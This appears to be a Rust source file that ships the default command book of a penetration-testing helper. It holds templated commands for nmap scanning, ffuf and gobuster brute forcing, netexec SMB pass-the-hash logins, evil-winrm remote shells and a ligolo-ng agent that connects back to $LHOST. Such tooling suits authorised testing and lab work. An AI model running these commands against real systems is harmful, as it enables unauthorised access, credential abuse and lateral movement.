//! The bundled, hand-editable command book. Written to `commands.toml` on first
//! run; the user can edit it freely afterwards. Templates keep variables such as
//! `$RHOST`, `$RUSER`, `$PASS`, `$DOMAIN`, `$LHOST` literal so `find-command`
//! inserts them unexpanded.

use crate::model::{CommandBook, CommandEntry};

fn e(name: &str, tool: &str, template: &str, note: &str) -> CommandEntry {
    CommandEntry {
        name: name.into(),
        tool: tool.into(),
        template: template.into(),
        note: note.into(),
    }
}

pub fn defaults() -> CommandBook {
    CommandBook {
        commands: vec![
            // nmap
            e("nmap-full-tcp", "nmap", "nmap -p- --min-rate 2000 -sV -sC -oA nmap/$RHOST $RHOST", "all TCP ports, scripts + versions"),
            e("nmap-top-udp", "nmap", "nmap -sU --top-ports 100 -oA nmap/udp_$RHOST $RHOST", "top 100 UDP ports"),
            // ffuf
            e("ffuf-dir", "ffuf", "ffuf -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt -u http://$RHOST/FUZZ -ic", "directory fuzzing"),
            e("ffuf-vhost", "ffuf", "ffuf -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt -u http://$RHOST/ -H 'Host: FUZZ.$DOMAIN' -ic", "virtual-host fuzzing"),
            // gobuster
            e("gobuster-dir", "gobuster", "gobuster dir -u http://$RHOST/ -w /usr/share/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt", "directory brute force"),
            e("gobuster-dns", "gobuster", "gobuster dns -d $DOMAIN -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt", "DNS subdomain brute force"),
            // netexec (nxc)
            e("nxc-smb-creds", "nxc", "nxc smb $RHOST -u $RUSER -p $PASS", "SMB auth with password"),
            e("nxc-smb-hash", "nxc", "nxc smb $RHOST -u $RUSER -H $HASH", "SMB pass-the-hash"),
            e("nxc-smb-shares", "nxc", "nxc smb $RHOST -u $RUSER -p $PASS --shares", "enumerate SMB shares"),
            e("nxc-ldap-kerberos", "nxc", "nxc ldap $DC -u $RUSER -k --use-kcache", "LDAP with Kerberos ccache"),
            // evil-winrm
            e("evil-winrm-pass", "evil-winrm", "evil-winrm -i $RHOST -u $RUSER -p $PASS", "WinRM shell with password"),
            e("evil-winrm-hash", "evil-winrm", "evil-winrm -i $RHOST -u $RUSER -H $HASH", "WinRM shell pass-the-hash"),
            // ligolo-ng
            e("ligolo-proxy", "ligolo-ng", "ligolo-proxy -selfcert -laddr 0.0.0.0:11601", "start the ligolo proxy/server"),
            e("ligolo-agent", "ligolo-ng", "ligolo-agent -connect $LHOST:11601 -ignore-cert", "connect the agent back to us"),
        ],
    }
}
